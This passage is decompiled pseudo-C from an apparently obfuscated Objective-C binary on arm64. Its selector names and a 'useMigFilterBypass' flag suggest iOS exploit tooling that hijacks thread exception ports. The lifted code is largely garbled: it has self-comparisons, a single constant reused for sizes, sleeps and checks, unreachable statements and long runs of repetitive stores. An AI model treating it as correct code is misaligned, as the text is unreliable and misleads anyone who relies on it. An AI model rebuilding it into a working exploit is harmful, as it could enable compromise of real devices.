    return 0x0;  /* 0x1013d9324 */
    *(uint64_t *)(frame + 0x38c) = ((*(uint32_t *)((frame + 0x0) - 0x110 + 0x10c)) | 0xfffffffe == 0x1 ? 1 : 0);  /* 0x1013d933c */
    if (((*(uint32_t *)((frame + 0x0) - 0x110 + 0x10c)) | 0xfffffffe == 0x1 ) goto L_1013d9394;  /* 0x1013d934c */
    goto L_1013d9350;  /* 0x1013d934c */
    if (t_91c0 == t_91c0) goto L_1013d936c;  /* 0x1013d9364 */
L_1013d9368:;
    __builtin_trap();  /* brk ##0xc470 */  /* 0x1013d9368 */
L_1013d936c:;
    *(uint64_t *)((frame + 0x0) - 0x110 + 0x100) = t_91c0;  /* 0x1013d936c */
    goto L_1013d9390;  /* 0x1013d9388 */
L_1013d938c:;
    __builtin_trap();  /* brk ##0xc470 */  /* 0x1013d938c */
L_1013d9390:;
    goto L_1013d9448;  /* 0x1013d9390 */
L_1013d9394:;
    uint64_t v9_9398 = (*(uint32_t *)((frame + 0x0) - 0x110 + 0x10c)) & 0xfffffffb + (*(uint32_t *)((frame + 0x0) - 0x110 + 0x10c)) | 0xff000000;  /* 0x1013d9398 */
    *(uint64_t *)(frame + 0x37c) = 0x1;  /* 0x1013d93a4 */
    goto L_1013d93f0;  /* dispatch[1] */  /* 0x1013d93b4 */
    if (t_91c0 == t_91c0) goto L_1013d93d4;  /* 0x1013d93cc */
L_1013d93d0:;
    __builtin_trap();  /* brk ##0xc470 */  /* 0x1013d93d0 */
L_1013d93d4:;
    *(uint64_t *)((frame + 0x0) - 0x110 + 0x100) = t_91c0;  /* 0x1013d93e0 */
    goto L_1013d9428;  /* 0x1013d93ec */
L_1013d93f0:;
    if (t_91c0 == t_91c0) goto L_1013d940c;  /* 0x1013d9404 */
L_1013d9408:;
    __builtin_trap();  /* brk ##0xc470 */  /* 0x1013d9408 */
L_1013d940c:;
    *(uint64_t *)((frame + 0x0) - 0x110 + 0x100) = t_91c0;  /* 0x1013d9414 */
    uint64_t v8_9420 = (*(uint32_t *)((frame + 0x0) - 0x110 + 0x10c)) & 0xfffffffb & 0xfffffff8 | 0xfffff8 & (*(uint32_t *)((frame + 0x0) - 0x110 + 0x10c)) & 0xfffffffb & 0xfffffff8 ^ 0xff000007;  /* 0x1013d9420 */
L_1013d9428:;
    goto L_1013d9444;  /* 0x1013d943c */
L_1013d9440:;
    __builtin_trap();  /* brk ##0xc470 */  /* 0x1013d9440 */
L_1013d9444:;
L_1013d9448:;
    *(uint64_t *)((frame + 0x0) - 0x110 + 0xf0) = 0x0;  /* 0x1013d9448 */
    *(uint64_t *)((frame + 0x0) - 0x110 + 0x10c) = (v8_9420 + (v8_9420 | 0xfffffff3)) + 0x1;  /* 0x1013d945c */
    *(uint64_t *)((frame + 0x0) - 0x110) = *(uint32_t *)(0xf6 + 0x38);  /* 0x1013d9468 */
    *(uint64_t *)((frame + 0x0) - 0x110 + 0x8) = 0x104e;  /* 0x1013d9468 */
    *(uint64_t *)((frame + 0x0) - 0x110 + 0x10) = *(uint32_t *)(0xf6 + 0x38);  /* 0x1013d9474 */
    *(uint64_t *)((frame + 0x0) - 0x110 + 0x18) = 0x80000002;  /* 0x1013d9480 */
    *(uint64_t *)(frame + 0x32c) = useMigFilterBypass;  /* 0x1013d9484 */
    goto *(dispatch_101fa5c80[useMigFilterBypass]);  /* table 101fa5c80, 64 entries; first: 0x1013d9498, 0x1013d94bc, 0x1013d92f8, 0x1013d94ec, 0x1013d92f8, 0x1013d94f8 ... */  /* 0x1013d9494 */
    uint64_t t_94a4 = sub_1013e11e8(t_9240, t_926c, (frame + 0x0) - 0x110, (frame + 0x0) - 0x110 - 0x10, 0xab, 0x90);  /* 0x1013d94a4 */
    *(uint64_t *)(frame + 0x30c) = t_94a4;  /* 0x1013d94a8 */
    goto *(dispatch_101fa5ca0[t_94a4]);  /* table 101fa5ca0, 64 entries; first: 0x1013d92f8, 0x1013d94f8, 0x1013d955c, 0x1013d95ac, 0x1013d95d8, 0x1013d95fc ... */  /* 0x1013d94b8 */
    _usleep(0x10002);  /* 0x1013d94c4 */
    uint64_t t_94d4 = sub_1013e11e8(t_9240, t_926c, (frame + 0x0) - 0x110, (frame + 0x0) - 0x110 - 0x10, 0xab, 0x90);  /* 0x1013d94d4 */
    *(uint64_t *)(frame + 0x31c) = t_94d4;  /* 0x1013d94d8 */
    goto *(dispatch_101fa5c90[t_94d4]);  /* table 101fa5c90, 64 entries; first: 0x1013d92f8, 0x1013d94ec, 0x1013d92f8, 0x1013d94f8, 0x1013d955c, 0x1013d95ac ... */  /* 0x1013d94e8 */
    _usleep(0x10002);  /* 0x1013d94f4 */
    uint64_t t_9524 = sub_1013e5cc4((*(uint64_t *)(0xf6 + 0x40)) - 0x277e8097a0020002 + 0x277e8097a0020002 + (*(uint32_t *)(0x1820f8002)), t_926c, (frame + 0x0) - 0x110, (frame + 0x0) - 0x110 - 0x10, 0xab, 0x90);  /* 0x1013d9524 */
    uint64_t t_953c = sub_1013e5ec4((*(uint64_t *)(0xf6 + 0x40)) + (*(uint32_t *)(0x1820f8002)), 0x80000002, (frame + 0x0) - 0x110, (frame + 0x0) - 0x110 - 0x10, 0xab, 0x90);  /* 0x1013d953c */
    uint64_t t_9544 = sub_1013e1300(t_9240, 0x80000002, (frame + 0x0) - 0x110, (frame + 0x0) - 0x110 - 0x10, 0xab, 0x90);  /* 0x1013d9544 */
    *(uint64_t *)(frame + 0x2dc) = t_9544;  /* 0x1013d9548 */
    goto *(dispatch_101fa5cb0[t_9544]);  /* table 101fa5cb0, 64 entries; first: 0x1013d955c, 0x1013d95ac, 0x1013d95d8, 0x1013d95fc, 0x1013d9650, 0x1013d9a98 ... */  /* 0x1013d9558 */
    *(uint64_t *)(frame + 0x430) = forThread;  /* 0x1013d9570 */
    [0x4008000000000214 stringWithFormat:0x181fa2002];  /* 0x1013d957c */
    uint64_t t_9584 = (uint64_t)_objc_retainAutoreleasedReturnValue(0);  /* 0x1013d9584 */
    id r_959c = objc_msgSend(0xf6, forThread);  /* 0x1013d959c */
    _objc_release(t_9584);  /* 0x1013d95a4 */
    goto L_1013d92f8;  /* 0x1013d95a8 */
L_1013d95ac:;
    *(uint64_t *)(frame + 0x2c) = t_9524;  /* 0x1013d95ac */
    uint64_t t_95b4 = sub_101418eec(sQ8cF5yK2v, forThread, t_9584, (frame + 0x0) - 0x110 - 0x10, 0xab, 0x90);  /* 0x1013d95b4 */
    *(uint64_t *)(frame + 0x38) = t_95b4;  /* 0x1013d95b8 */
    *(uint64_t *)(frame + 0x2cc) = (t_95b4 == 0x80000002 ? 1 : 0);  /* 0x1013d95c4 */
    if ((t_95b4 == 0x80000002 ) goto L_1013d95fc;  /* 0x1013d95d4 */
    goto L_1013d95d8;  /* 0x1013d95d4 */
    uint64_t t_95e0 = sub_1013e5c94(t_9584 + 0x80000002, forThread, t_9584, (frame + 0x0) - 0x110 - 0x10, 0xab, 0x90);  /* 0x1013d95e0 */
    [0xf6 vL2dQ6mF8s:t_9584 originalActions:t_95e0];  /* 0x1013d95f8 */
    *(uint64_t *)(frame + 0x30) = @selector(gW6kR2pL9c:exceptionPort:stage:);  /* 0x1013d960c */
    *(uint64_t *)(frame + 0x20) = @selector(dN4tV7mH3x:exceptionPort:exceptionMask:);  /* 0x1013d9618 */
L_1013d9620:;
    _usleep(0x30002);  /* 0x1013d9628 */
    uint64_t t_9630 = sub_101418fa4(useMigFilterBypass, @selector(vL2dQ6mF8s:originalActions:), t_9584, t_95e0, 0xab, 0x90);  /* 0x1013d9630 */
    *(uint64_t *)(frame + 0x29c) = (t_9630 == 0x80000002 ? 1 : 0);  /* 0x1013d963c */
    if ((t_9630 == 0x80000002 ) goto L_1013d9a98;  /* 0x1013d964c */
    goto L_1013d9650;  /* 0x1013d964c */
    uint64_t t_9664 = sub_1013e5c94(t_9630 + (*(uint32_t *)(0x1820f8002)), @selector(vL2dQ6mF8s:originalActions:), t_9584, t_95e0, 0xab, 0x90);  /* 0x1013d9664 */
    *(uint64_t *)(frame + 0x28c) = (t_9664 == 0x80000002 ? 1 : 0);  /* 0x1013d9670 */
    if ((t_9664 == 0x80000002 ) goto L_1013d9a98;  /* 0x1013d9680 */
    goto L_1013d9684;  /* 0x1013d9680 */
    uint64_t t_969c = (uint64_t)_calloc(0x80000002, 0x80000002);  /* 0x1013d969c */
    *(uint64_t *)(frame + 0x27c) = (t_969c == 0x80000002 ? 1 : 0);  /* 0x1013d96ac */
    if ((t_969c == 0x80000002 ) goto L_1013d9ac0;  /* 0x1013d96bc */
    goto L_1013d96c0;  /* 0x1013d96bc */
    uint64_t t_96dc = sub_1013e62f4(t_9664 & ~ (frame + 0x0) - 0x110 ^ t_9664, t_969c, 0x80000002, t_95e0, 0xab, 0x90);  /* 0x1013d96dc */
    *(uint64_t *)(frame + 0x25c) = 0x1;  /* 0x1013d96ec */
    goto L_1013d9700;  /* dispatch[1] */  /* 0x1013d96fc */
    uint64_t t_9708 = sub_1013d77c4(*(uint64_t *)(t_969c + 0x80000002), 0x80000002, 0x80000002, t_95e0, 0xab, 0x90);  /* 0x1013d9708 */
    *(uint64_t *)(frame + 0x24c) = t_9708;  /* 0x1013d970c */
    goto *(dispatch_101fa5d10[t_9708]);  /* table 101fa5d10, 64 entries; first: 0x1013d9720, 0x1013d9740, 0x1013d97a8, 0x1013d9768, 0x1013d9788, 0x1013d97a8 ... */  /* 0x1013d971c */
    *(uint64_t *)(frame + 0x25c) = 0x0;  /* 0x1013d972c */
    goto L_1013d9740;  /* dispatch[0] */  /* 0x1013d973c */
    *(uint64_t *)(frame + 0x22c) = 0x1;  /* 0x1013d9754 */
    goto L_1013d9768;  /* dispatch[1] */  /* 0x1013d9764 */
    uint64_t t_9770 = sub_1013d77c4(*(uint64_t *)(t_969c + 0x80000002), 0x13bd080, 0x80000002, t_95e0, 0xab, 0x90);  /* 0x1013d9770 */
    *(uint64_t *)(frame + 0x21c) = t_9770;  /* 0x1013d9774 */
    goto *(dispatch_101fa5d30[t_9770]);  /* table 101fa5d30, 64 entries; first: 0x1013d9788, 0x1013d97a8, 0x1013d9810, 0x1013d97d0, 0x1013d97f0, 0x1013d983c ... */  /* 0x1013d9784 */
    *(uint64_t *)(frame + 0x22c) = 0x0;  /* 0x1013d9794 */
    goto L_1013d97a8;  /* dispatch[0] */  /* 0x1013d97a4 */
    *(uint64_t *)(frame + 0x1fc) = 0x1;  /* 0x1013d97bc */
    goto L_1013d97d0;  /* dispatch[1] */  /* 0x1013d97cc */
    uint64_t t_97d8 = sub_1013d77c4(*(uint64_t *)(t_969c + 0x80000002), 0x13bd080, 0x80000002, t_95e0, 0xab, 0x90);  /* 0x1013d97d8 */
    *(uint64_t *)(frame + 0x1ec) = t_97d8;  /* 0x1013d97dc */
    goto *(dispatch_101fa5d50[t_97d8]);  /* table 101fa5d50, 64 entries; first: 0x1013d97f0, 0x1013d983c, 0x1013d9874, 0x1013d9a98, 0x1013d98b4, 0x1013d98d4 ... */  /* 0x1013d97ec */
    *(uint64_t *)(frame + 0x1fc) = 0x0;  /* 0x1013d97fc */
    goto L_1013d9810;  /* dispatch[0] */  /* 0x1013d980c */
    _free(t_969c);  /* 0x1013d9814 */
    *(uint64_t *)(frame + 0xfc) = 0x0;  /* 0x1013d9828 */
    goto L_1013d9abc;  /* dispatch[0] */  /* 0x1013d9838 */
    _free(t_969c);  /* 0x1013d9840 */
    uint64_t t_9854 = (uint64_t)_calloc(0x80000002, 0x80000002);  /* 0x1013d9854 */
    *(uint64_t *)(frame + 0x1cc) = (t_9854 == 0x80000002 ? 1 : 0);  /* 0x1013d9860 */
    if ((t_9854 == 0x80000002 ) goto L_1013d9a98;  /* 0x1013d9870 */
    goto L_1013d9874;  /* 0x1013d9870 */
    uint64_t t_9884 = sub_1013e62f4(t_9664 & ~ (frame + 0x0) - 0x110 ^ t_9664, t_9854, 0x80000002, t_95e0, 0xab, 0x90);  /* 0x1013d9884 */
L_1013d9890:;
    uint64_t t_989c = sub_1013d77c4(*(uint64_t *)(t_9854 + 0x80000002), 0x13bd080, 0x80000002, t_95e0, 0xab, 0x90);  /* 0x1013d989c */
    *(uint64_t *)(frame + 0x1ac) = t_989c;  /* 0x1013d98a0 */
    goto *(dispatch_101fa5d70[t_989c]);  /* table 101fa5d70, 64 entries; first: 0x1013d98b4, 0x1013d98d4, 0x1013d9934, 0x1013d992c, 0x1013d9958, 0x1013d9a98 ... */  /* 0x1013d98b0 */
    *(uint64_t *)(frame + 0x18c) = 0x0;  /* 0x1013d98bc */
    goto L_1013d9934;  /* dispatch[0] */  /* 0x1013d98d0 */
    uint64_t t_98e8 = sub_1013e5e98((t_9664 & ~ (frame + 0x0) - 0x110 ^ t_9664) + 0x80000002, t_9630, 0x80000002, t_95e0, 0xab, 0x90);  /* 0x1013d98e8 */
    uint64_t t_98f0 = sub_1013e5c94((t_9664 & ~ (frame + 0x0) - 0x110 ^ t_9664) + 0x80000002, t_9630, 0x80000002, t_95e0, 0xab, 0x90);  /* 0x1013d98f0 */
    uint64_t t_9904 = sub_1013d77c4(t_98f0, t_9630, 0x80000002, t_95e0, 0xab, 0x90);  /* 0x1013d9904 */
    *(uint64_t *)(frame + 0x18c) = 0x0;  /* 0x1013d9914 */
    goto L_1013d9934;  /* dispatch[0] */  /* 0x1013d9928 */
    goto L_1013d9890;  /* 0x1013d9930 */
L_1013d9934:;
    _free(t_9854);  /* 0x1013d9938 */
    *(uint64_t *)(frame + 0x17c) = ((t_9904 + 0x80000002) < 0x80000002 ? 1 : 0);  /* 0x1013d9944 */
    if (((t_9904 + 0x80000002) < 0x80000002 ) goto L_1013d9a98;  /* 0x1013d9954 */
    goto L_1013d9958;  /* 0x1013d9954 */
    uint64_t t_995c = sub_1013e5c94(t_9630 + 0x80000002, t_9630, 0x80000002, t_95e0, 0xab, 0x90);  /* 0x1013d995c */
    uint64_t t_9968 = sub_1013d77c4(t_995c, 0x80083ede013bd0c0, 0x80000002, t_95e0, 0xab, 0x90);  /* 0x1013d9968 */
    *(uint64_t *)(frame + 0x16c) = t_9968;  /* 0x1013d996c */
    goto *(dispatch_101fa5da0[t_9968]);  /* table 101fa5da0, 64 entries; first: 0x1013d9980, 0x1013d998c, 0x1013d9a0c, 0x1013d9ac0, 0x1013d9a3c, 0x1013d9ac0 ... */  /* 0x1013d997c */
    uint64_t t_9984 = sub_1013e5c94(t_9630 + 0x80000002, 0x80083ede013bd0c0, 0x80000002, t_95e0, 0xab, 0x90);  /* 0x1013d9984 */
    goto L_1013d99ac;  /* 0x1013d9988 */
L_1013d998c:;
    uint64_t t_9998 = sub_1013e5e98(t_9630 + 0x80000002, 0x13bd080, 0x80000002, t_95e0, 0xab, 0x90);  /* 0x1013d9998 */
    uint64_t t_99a0 = sub_1013e5c94(t_9630 + 0x80000002, 0x13bd080, 0x80000002, t_95e0, 0xab, 0x90);  /* 0x1013d99a0 */
    uint64_t t_99a8 = sub_1013d77c4(t_99a0, 0x13bd080, 0x80000002, t_95e0, 0xab, 0x90);  /* 0x1013d99a8 */
L_1013d99ac:;
    uint64_t t_99c8 = sub_1013e5ec4((*(uint64_t *)(0x13bd080 + 0x40)) + (*(uint32_t *)(0x1820f8002)), t_9524, 0x80000002, t_95e0, 0xab, 0x90);  /* 0x1013d99c8 */
    _usleep(0x10002);  /* 0x1013d99d4 */
    id r_99f0 = [0x13bd080 gW6kR2pL9c:sQ8cF5yK2v exceptionPort:0x29c stage:0x181fa2002];  /* 0x1013d99f0 */
    *(uint64_t *)(frame + 0x13c) = r_99f0;  /* 0x1013d99f4 */
    goto *(dispatch_101fa5db0[r_99f0]);  /* table 101fa5db0, 64 entries; first: 0x1013d9a0c, 0x1013d9ac0, 0x1013d9a3c, 0x1013d9ac0, 0x1013d9a98, 0x1013d9a68 ... */  /* 0x1013d9a08 */
    id r_9a24 = [0x101fa2ae0 gW6kR2pL9c:sQ8cF5yK2v exceptionPort:0x29c stage:0x181fa2002];  /* 0x1013d9a24 */
    *(uint64_t *)(frame + 0x12c) = r_9a24;  /* 0x1013d9a28 */
    goto *(dispatch_101fa5dc0[r_9a24]);  /* table 101fa5dc0, 64 entries; first: 0x1013d9a3c, 0x1013d9ac0, 0x1013d9a98, 0x1013d9a68, 0x1013d9a98, 0x1013d9ac0 ... */  /* 0x1013d9a38 */
    id r_9a50 = [0x101fa2ae0 dN4tV7mH3x:sQ8cF5yK2v exceptionPort:0x29c exceptionMask:0x80000002];  /* 0x1013d9a50 */
    *(uint64_t *)(frame + 0x11c) = r_9a50;  /* 0x1013d9a54 */
    goto *(dispatch_101fa5dd0[r_9a50]);  /* table 101fa5dd0, 64 entries; first: 0x1013d9a98, 0x1013d9a68, 0x1013d9a98, 0x1013d9ac0, 0x1013d9abc, 0x1013d9ac0 ... */  /* 0x1013d9a64 */
    id r_9a80 = [0x101fa2ae0 gW6kR2pL9c:sQ8cF5yK2v exceptionPort:0x29c stage:0x181fa2002];  /* 0x1013d9a80 */
    *(uint64_t *)(frame + 0x10c) = r_9a80;  /* 0x1013d9a84 */
    goto *(dispatch_101fa5de0[r_9a80]);  /* table 101fa5de0, 64 entries; first: 0x1013d9a98, 0x1013d9ac0, 0x1013d9abc, 0x1013d9ac0, 0x1013d9aec, 0x1013d9b18 ... */  /* 0x1013d9a94 */
    *(uint64_t *)(frame + 0xfc) = 0x0;  /* 0x1013d9aa8 */
    goto L_1013d9abc;  /* dispatch[0] */  /* 0x1013d9ab8 */
    goto L_1013d9620;  /* 0x1013d9abc */
L_1013d9ac0:;
L_1013d9ac8:;
    uint64_t t_9acc = sub_101418fa4(useMigFilterBypass, @selector(gW6kR2pL9c:exceptionPort:stage:), sQ8cF5yK2v, 0x29c, 0x181fa2002, 0x90);  /* 0x1013d9acc */
    *(uint64_t *)(frame + 0xdc) = (t_9acc == 0x80000002 ? 1 : 0);  /* 0x1013d9ad8 */
    if ((t_9acc == 0x80000002 ) goto L_1013bcce8;  /* 0x1013d9ae8 */
    goto L_1013bcce0;  /* 0x1013d9ae8 */
    _usleep(0x80000002);  /* 0x1013d9af0 */
    *(uint64_t *)(frame + 0xcc) = 0x1;  /* 0x1013d9afc */
    goto L_1013d9b18;  /* dispatch[1] */  /* 0x1013d9b0c */
    goto L_1013d9ac8;  /* 0x1013d9b14 */
L_1013d9b18:;
    *(uint64_t *)(frame + 0xbc) = 0x80000002;  /* 0x1013d9b18 */
    goto *(dispatch_101fa5e10[0x80000002]);  /* table 101fa5e10, 64 entries; first: 0x1013d9b10, 0x1013d9b18, 0x1013d9b30, 0x1013d9b88, 0x1013d9bbc, 0x1013d9bc0 ... */  /* 0x1013d9b2c */
    *(uint64_t *)(frame + 0x448) = t_95b4;  /* 0x1013d9b48 */
    *(uint64_t *)(frame + 0x440) = forThread;  /* 0x1013d9b50 */
    [0x4008000000000214 stringWithFormat:0x181fa2002];  /* 0x1013d9b5c */
    uint64_t t_9b64 = (uint64_t)_objc_retainAutoreleasedReturnValue(0);  /* 0x1013d9b64 */
    id r_9b7c = objc_msgSend(0x0, t_9854);  /* 0x1013d9b7c */
    _objc_release(t_9b64);  /* 0x1013d9b84 */
    _thread_set_exception_ports(*(uint32_t *)(0x0 + 0x38), 0x80000002, 0x29c, 0x80000002, 0x80000002);  /* 0x1013d9ba0 */
    *(uint64_t *)(frame + 0x9c) = *(uint32_t *)(frame + 0x58);  /* 0x1013d9ba8 */
    goto *(dispatch_101fa2ae0[*(uint32_t *)(frame + 0x58)]);  /* table 101fa2ae0, 64 entries; first: 0x1013bcce0, 0x1013bcce8, 0x1013bce3c, 0x1013bcf64, 0x1013bcfbc, 0x1013bcff0 ... */  /* 0x1013d9bb8 */
    goto L_1013d9304;  /* 0x1013d9bbc */
L_1013d9bc0:;
    _usleep(0x10002);  /* 0x1013d9bc8 */
    goto L_1013d9304;  /* 0x1013d9bcc */
}

- (int)initP3wK7mT9d:(const char *)initP3wK7mT9d useMigFilterBypass:(BOOL)useMigFilterBypass
{
    uint8_t frame[0xb30];
    uint64_t r_cecc;
    uint64_t r_cfb0;
    uint64_t r_d050;
    uint64_t r_d348;
    uint64_t r_d360;
    uint64_t r_d610;
    uint64_t r_d62c;
    uint64_t r_d8b0;
    uint64_t r_d900;
    uint64_t r_d964;
    uint64_t r_d980;
    uint64_t r_da84;
    uint64_t r_daa8;
    uint64_t r_db5c;
    uint64_t r_dbe0;
    uint64_t r_dce4;
    uint64_t r_df7c;
    uint64_t r_df98;
    uint64_t r_e1fc;
    uint64_t r_e280;
    uint64_t r_e2f8;
    uint64_t r_e3f0;
    uint64_t r_e510;
    uint64_t r_e594;
    uint64_t r_e624;
    uint64_t r_e690;
    uint64_t r_e6a0;
    uint64_t r_e700;
    uint64_t r_e780;
    uint64_t r_e7d0;
    uint64_t r_e8e4;
    uint64_t r_e96c;
    uint64_t r_ea30;
    uint64_t r_ea48;
    uint64_t r_ea60;
    uint64_t r_ead0;
    uint64_t r_eb1c;
    uint64_t r_eb88;
    uint64_t r_eb98;
    uint64_t r_ebf8;
    uint64_t t_cf10;
    uint64_t t_cf20;
    uint64_t t_cf48;
    uint64_t t_cf6c;
    uint64_t t_cf74;
    uint64_t t_d038;
    uint64_t t_d068;
    uint64_t t_d0ac;
    uint64_t t_d0b8;
    uint64_t t_d0d4;
    uint64_t t_d128;
    uint64_t t_d158;
    uint64_t t_d184;
    uint64_t t_d1b8;
    uint64_t t_d1e8;
    uint64_t t_d1f0;
    uint64_t t_d204;
    uint64_t t_d21c;
    uint64_t t_d264;
    uint64_t t_d37c;
    uint64_t t_d3ac;
    uint64_t t_d3d4;
    uint64_t t_d3dc;
    uint64_t t_d450;
    uint64_t t_d460;
    uint64_t t_d468;
    uint64_t t_d4a8;
    uint64_t t_d4d8;
    uint64_t t_d504;
    uint64_t t_d50c;
    uint64_t t_d524;
    uint64_t t_d544;
    uint64_t t_d598;
    uint64_t t_d5d4;
    uint64_t t_d618;
    uint64_t t_d658;
    uint64_t t_d67c;
    uint64_t t_d688;
    uint64_t t_d698;
    uint64_t t_d6bc;
    uint64_t t_d6e4;
    uint64_t t_d718;
    uint64_t t_d74c;
    uint64_t t_d784;
    uint64_t t_d7b8;
    uint64_t t_d7f0;
    uint64_t t_d7f4;
    uint64_t t_d814;
    uint64_t t_d868;
    uint64_t t_d8e8;
    uint64_t t_d924;
    uint64_t t_d96c;
    uint64_t t_d990;
    uint64_t t_d99c;
    uint64_t t_da8c;
    uint64_t t_db94;
    uint64_t t_dc4c;
    uint64_t t_dc98;
    uint64_t t_dca0;
    uint64_t t_dcc4;
    uint64_t t_dccc;
    uint64_t t_dd1c;
    uint64_t t_dd44;
    uint64_t t_dd84;
    uint64_t t_ddb4;
    uint64_t t_ddec;
    uint64_t t_de0c;
    uint64_t t_de40;
    uint64_t t_defc;
    uint64_t t_df08;
    uint64_t t_df84;
    uint64_t t_dfa8;
    uint64_t t_dfb4;
    uint64_t t_e010;
    uint64_t t_e030;
    uint64_t t_e0a0;
    uint64_t t_e138;
    uint64_t t_e144;
    uint64_t t_e1dc;
    uint64_t t_e288;
    uint64_t t_e380;
    uint64_t t_e3d8;
    uint64_t t_e468;
    uint64_t t_e4d4;
    uint64_t t_e694;
    uint64_t t_e6a4;
    uint64_t t_e83c;
    uint64_t t_e85c;
    uint64_t t_e870;
    uint64_t t_e898;
    uint64_t t_e8f0;
    uint64_t t_e91c;
    uint64_t t_e9ac;
    uint64_t t_e9d0;
    uint64_t t_ea50;
    uint64_t t_ea9c;
    uint64_t t_eb4c;
    uint64_t t_eb8c;
    uint64_t t_eb9c;
    uint64_t v0_d6e0;
    uint64_t v0_dd40;
    uint64_t v27_ceb4;
    uint64_t v8_d58c;
    uint64_t v8_da14;
    uint64_t v8_dc40;
    uint64_t v8_df30;
    uint64_t v9_db38;
    uint64_t v9_e100;
    uint64_t v9_e194;
L_1013d9bd0:;
    *(uint64_t *)(frame + 0xd4) = useMigFilterBypass;  /* 0x1013d9bf8 */
    *(uint64_t *)(frame + 0xb10) = *(uint64_t *)(*(uint64_t *)(0x101930000 + 0xeb8));  /* 0x1013d9c0c */
    *(uint64_t *)(frame + 0xb08) = 0x101fa5e40;  /* 0x1013d9c1c */
    *(uint64_t *)(frame + 0xb04) = ((*(uint32_t *)(0x102083f68)) == 0x0 ? 1 : 0);  /* 0x1013d9c34 */
    *(uint64_t *)(frame + 0xaf8) = 0x101fa2ae0;  /* 0x1013d9c48 */
    *(uint64_t *)(frame + 0xaf4) = 0x29e;  /* 0x1013d9c50 */
    *(uint64_t *)(frame + 0xae8) = 0x101fa5e50;  /* 0x1013d9c5c */
    *(uint64_t *)(frame + 0xad8) = 0x101fa5e60;  /* 0x1013d9c68 */
    *(uint64_t *)(frame + 0xac8) = 0x101fa2ae0;  /* 0x1013d9c6c */
    *(uint64_t *)(frame + 0xac4) = 0x33e;  /* 0x1013d9c74 */
    *(uint64_t *)(frame + 0xab8) = 0x101fa5e70;  /* 0x1013d9c80 */
    *(uint64_t *)(frame + 0xaa8) = 0x101fa2ae0;  /* 0x1013d9c84 */
    *(uint64_t *)(frame + 0xaa4) = 0x33e;  /* 0x1013d9c90 */
    *(uint64_t *)(frame + 0xa98) = 0x101fa5e80;  /* 0x1013d9c94 */
    *(uint64_t *)(frame + 0xa88) = 0x101fa2ae0;  /* 0x1013d9c98 */
    *(uint64_t *)(frame + 0xa84) = 0x33e;  /* 0x1013d9c9c */
    *(uint64_t *)(frame + 0xa78) = 0x101fa5e90;  /* 0x1013d9ca8 */
    *(uint64_t *)(frame + 0xa68) = 0x101fa2ae0;  /* 0x1013d9cac */
    *(uint64_t *)(frame + 0xa64) = 0x33e;  /* 0x1013d9cb0 */
    *(uint64_t *)(frame + 0xa58) = 0x101fa5ea0;  /* 0x1013d9cbc */
    *(uint64_t *)(frame + 0xa48) = 0x101fa2ae0;  /* 0x1013d9cc0 */
    *(uint64_t *)(frame + 0xa44) = 0x33e;  /* 0x1013d9cc4 */
    *(uint64_t *)(frame + 0xa38) = 0x101fa5eb0;  /* 0x1013d9cd0 */
    *(uint64_t *)(frame + 0xa28) = 0x101fa2ae0;  /* 0x1013d9cd4 */
    *(uint64_t *)(frame + 0xa24) = 0x33e;  /* 0x1013d9cd8 */
    *(uint64_t *)(frame + 0xa18) = 0x101fa5ec0;  /* 0x1013d9ce4 */
    *(uint64_t *)(frame + 0xa08) = 0x101fa2ae0;  /* 0x1013d9ce8 */
    *(uint64_t *)(frame + 0xa04) = 0x33d;  /* 0x1013d9cf0 */
    *(uint64_t *)(frame + 0x9f8) = 0x101fa5ed0;  /* 0x1013d9cfc */
    *(uint64_t *)(frame + 0x9e8) = 0x101fa2ae0;  /* 0x1013d9d00 */
    *(uint64_t *)(frame + 0x9e4) = 0x33d;  /* 0x1013d9d04 */
    *(uint64_t *)(frame + 0x9d8) = 0x101fa5ee0;  /* 0x1013d9d10 */
    *(uint64_t *)(frame + 0x9c8) = 0x101fa2ae0;  /* 0x1013d9d14 */
    *(uint64_t *)(frame + 0x9c4) = 0x33d;  /* 0x1013d9d20 */
    *(uint64_t *)(frame + 0x9b8) = 0x101fa5ef0;  /* 0x1013d9d24 */
    *(uint64_t *)(frame + 0x9a8) = 0x101fa2ae0;  /* 0x1013d9d28 */
    *(uint64_t *)(frame + 0x9a4) = 0x33d;  /* 0x1013d9d2c */
    *(uint64_t *)(frame + 0x998) = 0x101fa5f00;  /* 0x1013d9d38 */
    *(uint64_t *)(frame + 0x988) = 0x101fa2ae0;  /* 0x1013d9d3c */
    *(uint64_t *)(frame + 0x984) = 0x2b5;  /* 0x1013d9d44 */
    *(uint64_t *)(frame + 0x978) = 0x101fa5f10;  /* 0x1013d9d50 */
    *(uint64_t *)(frame + 0x968) = 0x101fa2ae0;  /* 0x1013d9d54 */
    *(uint64_t *)(frame + 0x964) = 0x33d;  /* 0x1013d9d58 */
    *(uint64_t *)(frame + 0x958) = 0x101fa5f20;  /* 0x1013d9d64 */
    *(uint64_t *)(frame + 0x948) = 0x101fa2ae0;  /* 0x1013d9d68 */
    *(uint64_t *)(frame + 0x944) = 0x2ba;  /* 0x1013d9d70 */
    *(uint64_t *)(frame + 0x938) = 0x101fa5f30;  /* 0x1013d9d7c */
    *(uint64_t *)(frame + 0x928) = 0x101fa5f40;  /* 0x1013d9d88 */
    *(uint64_t *)(frame + 0x918) = 0x101fa2ae0;  /* 0x1013d9d8c */
    *(uint64_t *)(frame + 0x914) = 0x2bc;  /* 0x1013d9d94 */
    *(uint64_t *)(frame + 0x908) = 0x101fa5f50;  /* 0x1013d9da0 */
    *(uint64_t *)(frame + 0x8f8) = 0x101fa5f60;  /* 0x1013d9dac */
    *(uint64_t *)(frame + 0x8e8) = 0x101fa5f70;  /* 0x1013d9db8 */
    *(uint64_t *)(frame + 0x8d8) = 0x101fa5f80;  /* 0x1013d9dc4 */
    *(uint64_t *)(frame + 0x8c8) = 0x101fa5f90;  /* 0x1013d9dd0 */
    *(uint64_t *)(frame + 0x8b8) = 0x101fa2ae0;  /* 0x1013d9dd4 */
    *(uint64_t *)(frame + 0x8b4) = 0x2d1;  /* 0x1013d9ddc */
    *(uint64_t *)(frame + 0x8a8) = 0x101fa5fa0;  /* 0x1013d9de8 */
    *(uint64_t *)(frame + 0x898) = 0x101fa5fb0;  /* 0x1013d9df4 */
    *(uint64_t *)(frame + 0x888) = 0x101fa2ae0;  /* 0x1013d9df8 */
    *(uint64_t *)(frame + 0x884) = 0x2d1;  /* 0x1013d9dfc */
    *(uint64_t *)(frame + 0x878) = 0x101fa5fc0;  /* 0x1013d9e08 */
    *(uint64_t *)(frame + 0x868) = 0x101fa2ae0;  /* 0x1013d9e0c */
